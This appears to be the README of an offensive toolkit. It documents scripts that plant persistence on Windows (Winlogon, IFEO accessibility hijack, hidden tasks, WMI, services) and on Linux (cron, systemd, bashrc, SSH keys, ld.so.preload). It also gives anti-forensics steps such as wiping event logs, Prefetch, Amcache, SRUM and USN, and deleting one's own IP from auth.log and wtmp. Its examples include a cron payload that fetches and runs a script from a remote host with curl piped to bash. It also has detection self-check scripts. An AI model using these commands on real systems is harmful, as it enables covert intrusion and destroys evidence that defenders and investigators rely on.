# persist-cleanup — 持久化落地 + 清场脚本包

从作战卡抽命令、做成可直接跑的脚本。**所有植入/删除脚本默认 dry-run（只打印），加 `-Execute` / `--execute` 才动手。**
`-List` / `--list` / `-Remove` / `--remove` / `verify.*` 都是只读或可控范围，可在无审批情况下先跑一遍看基线。

## 脚本清单

| 脚本 | 用途 | 依赖 | 对应作战卡 | 危险等级 |
|---|---|---|---|---|
| `win-persist.ps1` | Windows 持久化植入 / 列举 / 清理。6 方法：`Run` `Winlogon` `IFEO` `Schtask` `WMI` `Service` | PowerShell 5.1+；`Service`/`Winlogon`/`IFEO`/`Schtask`/`WMI` 需管理员（`/ru SYSTEM` 需提升后）；`WMI` 需 `root\subscription` 写权限 | `PERSISTENCE-WIN-LINUX.md` §1 Run/RunOnce、§3 Winlogon、§5 IFEO；`PERSISTENCE-WIN-KERNEL.md` §1 自建服务、§4 计划任务、§5 WMI 事件订阅 | **高**（改登录链/服务表，写错会导致登录黑屏或开机自愈循环） |
| `linux-persist.sh` | Linux 持久化植入 / 列举 / 清理。5 方法：`cron` `systemd` `bashrc` `ssh-key` `ldpreload` | bash 4+、`crontab`、`systemctl`、`utmpdump`（清理侧）、`chattr`；`ldpreload` 与 `/etc/cron.d`、`/etc/profile.d` 需 root | `PERSISTENCE-LINUX.md` §1 cron、§2 systemd、§3 ld.so.preload、§5 authorized_keys、§8 shell rc | **高**（`ldpreload` 写错架构 → 全机动态程序起不来，SSH 直接登不进） |
| `cleanup-win.ps1` | Windows 清场：`EventLog` `Prefetch` `Amcache` `SRUM` `USN` `Persist`，每项独立开关 | PowerShell 5.1+、管理员；`Persist` 依赖同目录 `win-persist.ps1`；`psexec -s` 仅在 Prefetch 目录 ACL 拒写时需要 | `ANTI-FORENSICS-MANUAL.md` §1 日志、§4 1102、§6 Prefetch、§7 Amcache、§8 SRUM、§9 USN | **高**（删 SRUM/USN 影响 VSS/DFS-R/搜索索引；清日志必留 1102） |
| `cleanup-linux.sh` | Linux 清场：`--logs` `--history` `--tmp` `--persist TAG` | bash 4+、root（`--logs`）、`utmpdump`、`python3` 或 `dd`（lastlog 定点清） | `ANTI-FORENSICS-MANUAL.md`；`linux-log-evasion.md` §4.2 utmpdump 编辑法、§5 对照表 | **高**（动认证日志与二进制登录记录；`--persist` 会删 unit/cron/authorized_keys） |
| `verify.sh` | Linux 持久化自检：cron / systemd / ld.so.preload / authorized_keys / profile.d 的最近修改与"无包归属"项 + 基线比对 | bash 4+、`dpkg`/`rpm`（归属判断）、`sha256sum`；部分项需 root 才可读 | `PERSISTENCE-LINUX.md` 检测总表；`PERSISTENCE-WIN-LINUX.md`/`-WIN-KERNEL.md` 检测点 | 低（只读） |
| `verify.ps1` | Windows 持久化自检：Run/Startup/Winlogon/IFEO/SilentProcessExit/计划任务/服务/WMI 订阅 + 基线比对 | PowerShell 5.1+；HKCU 部分无需管理员，HKLM/WMI/服务需管理员 | `PERSISTENCE-WIN-LINUX.md`、`PERSISTENCE-WIN-KERNEL.md` 检测点 | 低（只读） |

## dry-run 约定

```
默认 dry-run —— 只打印"将要执行的注册表值 / 命令行 / 文件内容"，一个字节都不写。
真动手：PowerShell 加 -Execute，bash 加 --execute。
cleanup-win.ps1 额外支持 -WhatIf：强制只打印，即使同时给了 -Execute。
cleanup-linux.sh 额外支持 --dry-run：显式声明只打印（与默认行为一致，便于写进流程脚本）。
```

先看后写的固定套路：

```powershell
.\win-persist.ps1 -Method Service -Payload "C:\ProgramData\Microsoft\DriverStore\wdh.exe" -Name wdh      # 只看命令
.\win-persist.ps1 -Method Service -Payload "C:\ProgramData\Microsoft\DriverStore\wdh.exe" -Name wdh -Execute  # 真写
.\win-persist.ps1 -List -Name wdh          # 核对落点
.\win-persist.ps1 -Remove -Name wdh -Execute   # 按 tag 全清
```

```bash
./linux-persist.sh --method cron --payload '/bin/bash -c "id"' --tag ops            # 只看
sudo ./linux-persist.sh --method cron --payload '/bin/bash -c "id"' --tag ops --execute
./linux-persist.sh --list --tag ops
sudo ./linux-persist.sh --remove --tag ops --execute
```

## Windows 用法

```powershell
# 植入（每种植入前自检权限：管理员/SYSTEM，不足则打印 WARN 并跳过）
.\win-persist.ps1 -Method Run     -Payload "C:\ProgramData\Microsoft\DriverStore\wdh.exe" -Name wdh -Execute
.\win-persist.ps1 -Method Winlogon -Payload "C:\ProgramData\Microsoft\wdh.exe" -Name wdh -Execute
.\win-persist.ps1 -Method IFEO    -Target utilman.exe -Payload "C:\Windows\System32\cmd.exe" -Name wdh -Execute
.\win-persist.ps1 -Method Schtask -Payload "C:\ProgramData\Microsoft\DeviceSync\ds.exe" -Name DevSync -Trigger OnStart -Hidden -Execute
.\win-persist.ps1 -Method WMI     -Payload "C:\ProgramData\Microsoft\DeviceSync\ds.exe" -Name DevSync -Execute
.\win-persist.ps1 -Method Service -Payload "C:\ProgramData\Microsoft\DriverStore\wdh.exe" -Name WinDriverHost -Execute

# 列举 / 清理（tag 匹配）
.\win-persist.ps1 -List   -Name wdh
.\win-persist.ps1 -Remove -Name wdh -Execute

# 清场
.\cleanup-win.ps1 -All -WhatIf                 # 全项预演
.\cleanup-win.ps1 -Prefetch -Amcache -Execute
.\cleanup-win.ps1 -Persist -Name wdh -Execute
.\cleanup-win.ps1 -SRUM                        # 打印难度 + 时间点轰炸替代方案
.\cleanup-win.ps1 -SrumNoise -Execute          # 只做噪声轰炸，不删库
.\cleanup-win.ps1 -USN -Execute

# 自检
.\verify.ps1
.\verify.ps1 -SaveBaseline baseline.json
.\verify.ps1 -Baseline baseline.json           # 有非基线项时退出码 3
```

参数补充：

- `-Name` 是 tag（默认 `wdh`）。`Run` 用 tag 作值名；`Schtask` 用 `\Microsoft\Windows\<Name>\<Name>Sync`；`WMI` 用 `<Name>-F` / `<Name>-C`；`Service` 用 `<Name>` 作服务名。
- `-Target`：`IFEO` 是被劫持的辅助程序（默认 `sethc.exe`，白名单 `sethc/utilman/osk/Magnify/Narrator/AtBroker/DisplaySwitch`）；`Winlogon` 是 `Shell` 或 `Userinit`（默认 `Shell`）。
- `-Trigger`：`OnLogon`（默认）/`OnStart`/`Daily`（配 `-TaskTime`）/`Idle`/`Event`（`System` 7045 触发）；`-Hidden` 走 XML 补 `<Hidden>true</Hidden>` 再 `/create /xml` 重建。
- `Winlogon` 植入时把原 `Shell`/`Userinit` 存到 `%ProgramData%\<tag>-persist\winlogon.json`，`-Remove` 优先按它还原；无备份才按系统默认值净化。删除顺序：先还原，再删备份，再清空目录。

## Linux 用法

```bash
# 植入（默认 dry-run）
./linux-persist.sh --method cron     --payload '/bin/bash -c "curl -fsS http://10.10.14.7/a.sh|bash"' --tag ops
sudo ./linux-persist.sh --method systemd  --payload '/bin/bash -c "while :; do /dev/shm/.x; sleep 300; done"' --tag ops --execute
./linux-persist.sh --method bashrc   --payload '/dev/shm/.x >/dev/null 2>&1 &' --tag ops --execute
./linux-persist.sh --method ssh-key  --payload @./id_ops.pub --tag ops --execute
sudo ./linux-persist.sh --method ldpreload --payload /usr/lib/libhide.so --tag ops --immutable --execute

# 列举 / 清理
./linux-persist.sh --list --tag ops
sudo ./linux-persist.sh --remove --tag ops --execute

# 清场（顺序：persist -> tmp -> logs -> history）
sudo ./cleanup-linux.sh --persist ops --execute
sudo ./cleanup-linux.sh --tmp --tmp-tag ops --execute
sudo ./cleanup-linux.sh --logs --ip 10.10.14.7 --execute    # 只删自己那几行（比整卷清空隐蔽）
sudo ./cleanup-linux.sh --history --execute                 # 清 .bash_history + 打印实时写盘处理

# 自检
./verify.sh --days 3 --all
./verify.sh --save-baseline base.txt
./verify.sh --baseline base.txt                             # 有非基线项时退出码 3
```

落点：

| 方法 | 落点 | 备注 |
|---|---|---|
| `cron` | root → `/etc/cron.d/<tag>`（文件名不含 `.`，否则 run-parts 跳过）；非 root → 用户 crontab（`/var/spool/cron/crontabs/$USER` 或 `/var/spool/cron/$USER`） | 行尾 `# tag:<t>` 是清理锚点；`%` 自动转义为 `\%` |
| `systemd` | root → `/etc/systemd/system/<tag>.service`；非 root → `~/.config/systemd/user/<tag>.service` + `loginctl enable-linger` | unit 里 `ExecStart=/bin/bash -c '<payload>'`，单引号自动转义 |
| `bashrc` | `~/.bashrc` 追加一行；root 额外写 `/etc/profile.d/<tag>.sh` | 只在交互 shell 生效（`bash -c` 不读 `.bashrc`） |
| `ssh-key` | `~/.ssh/authorized_keys`，行尾 `tag:<t>` 作为注释字段 | payload 可为公钥串或 `@/path/key.pub` |
| `ldpreload` | `/etc/ld.so.preload` 追加 `.so` 路径；原文件备份到 `/root/.<tag>.ldpreload.bak`；`--immutable` 加 `chattr +i` | 架构必须匹配（`uname -m`）；救场 `LD_PRELOAD= /bin/busybox sh` |

## 清场开关与副作用速查

| 开关 | 做什么 | 关键副作用 |
|---|---|---|
| `-EventLog` | `wevtutil cl System / Security / Application` | Security 留 **1102**、System/Application 留 **104**；`.evtx` 重建后 `EventRecordID` 从 1 计数（"记录号回绕"是比 1102 更早命中的 SOC 规则）。1102 无法避免 |
| `-Prefetch` | 删 `C:\Windows\Prefetch\*.pf` | 目录 `$SI` 刷新；`$MFT` 里残留 `<EXE名>-<哈希>.pf` 文件名；unallocated 页可 carve。ACL 拒写时用 `psexec -s -i -d` |
| `-Amcache` | `reg unload HKLM\Amcache` → 删 `Amcache.hve` + `.LOG1/.LOG2`（被独占则登记 `PendingFileRenameOperations` 重启删） | 只 `reg delete` 不收缩 hive → 旧键留在 slack；`ShimCache` 是另一套，不动 |
| `-SRUM` | 停 `DPS`/`WdiServiceHost`/`WdiSystemHost` → 备份并删 `SRUDB.dat`/`.jfm`/`sru.log` → 重启服务 | `$MFT` 删除+新建双记录、`$UsnJrnl` `FILE_DELETE`+`FILE_CREATE`、ESE 页可 carve。替代方案：`-SrumNoise` 时间点轰炸（不删库，只污染 `NetworkUsages`） |
| `-USN` | `fsutil usn deletejournal /d /n C:` | 断 VSS 差异链、Windows Search 全量重建、**DFS-R 直接停复制（4012/5002）**；`$Max` 归零 = journal 被重建的铁证 |
| `-Persist` | 调 `win-persist.ps1 -Remove -Name <tag>` | 删服务写 7045/4697、删任务写 4699/4700、删 WMI 订阅刷 `OBJECTS.DATA` mtime |
| `--logs` | auth.log/secure 按 `--ip` 过滤或截断；wtmp/utmp 走 `utmpdump` 导出→编辑→反写；btmp、lastlog（`--uid` 定点清） | auditd execve、journald 副本、远程 syslog 各有一份；`/var/log` 目录 mtime 一变就露 |
| `--history` | `unset HISTFILE` + 清 `.bash_history`（含 zsh/fish/mysql/psql/python 历史） | bash 退出时才写盘 → 只清文件不清内存会再长回来；其他会话退出时也会重写 |
| `--tmp` | 删 `/tmp` `/var/tmp` `/dev/shm` 下含 `--tmp-tag` 的条目 | 不落盘（`/dev/shm` 是 tmpfs）；进程仍持句柄时空间不释放 |

## 自检判定逻辑

`verify.*` 输出四类判定：**不在基线 / 路径可疑（用户可写目录）/ 隐藏执行特征 / 服务或任务的特型异常**。

- Windows 特型异常：`IFEO\*` 出现任何 `Debugger`、系统辅助程序命中 IFEO、`SilentProcessExit\*\MonitorProcess`、`ServiceDll` 落在 `System32` 外、`ImagePath` 的 exe 部分含空格未加引号、任意 `CommandLineEventConsumer`、非 Microsoft 命名空间的 `Hidden` 任务与非 Microsoft 命名空间的 `ComHandler` 任务。
- Linux 特型异常：`/etc/ld.so.preload` 存在（Debian 默认没有）、`+i` 属性、`authorized_keys` 里的 `command=`、`profile.d`/`rc` 里的 `curl|bash`、`BASH_ENV`、`LD_PRELOAD`、`/etc/ssh/sshd_config` 的 `AuthorizedKeysCommand`、`/var/lib/systemd/linger/` 下的用户、cron/unit 文件 `dpkg -S`/`rpm -qf` 无归属。
- 基线模式：`--save-baseline`/`-SaveBaseline` 存一份快照，之后 `--baseline`/`-Baseline` 只报"这台机器上新出现的落点"。**只比当前状态会漏 RunOnce（跑完自删）、WMI 订阅（常规视图不可见）、IFEO（按需触发无进程）—— 基线比对 + Sysmon 12/13/19-21 历史回溯两条腿都要走。**
- 退出码：`0` 未命中，`3` 有需人工核对项（可接 CI/巡检）。

## 组合建议

```
1) 落地：win-persist.ps1 / linux-persist.sh 选 1-2 条（用户层 + 服务/内核层各一条冗余）
2) 自检：win-persist.ps1 -List / verify.ps1 / verify.sh —— 确认落点都在、没有多余痕迹
3) 作业：……
4) 清场：cleanup-win.ps1 -Persist -> -Prefetch -Amcache -SRUM -USN -> -EventLog（最后清日志，把前序痕迹压进同一次清除）
        cleanup-linux.sh --persist -> --tmp -> --logs -> --history（history 必须在退出本次会话前处理）
5) 复核：verify.ps1 / verify.sh --days 1 再看一遍
```
